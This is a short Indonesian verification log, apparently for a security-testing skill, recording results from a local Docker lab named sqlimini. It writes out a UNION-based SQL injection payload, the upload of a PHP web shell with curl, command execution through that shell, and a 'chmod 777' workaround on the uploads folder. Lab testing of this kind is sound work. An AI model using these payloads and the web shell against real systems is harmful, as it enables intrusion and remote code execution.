# Verifikasi

- Frontmatter: lolos `yaml_check` + `skill_lint`.
- Lab: sqlimini (php 8.2-apache + mysql 8.0, docker network sqlnet, port 8878).
- Bukti injeksi: `?email=a' UNION SELECT 1,@@version-- -` → `row: 1 8.0.46`.
- Bukti upload: `curl -F img=@sh.php` → `saved sh.php`.
- Bukti eksekusi: `/uploads/sh.php?c=id` → `SHELL-OK uid=33(www-data) gid=33(www-data) groups=33(www-data)`.
- Jebakan terbukti: percobaan pertama gagal `move_uploaded_file ... Permission denied` karena `uploads/` milik root → `chmod 777` (tercatat di jebakan skill).
- Kontrol negatif: `?email=zzz` → tanpa baris, tanpa versi.
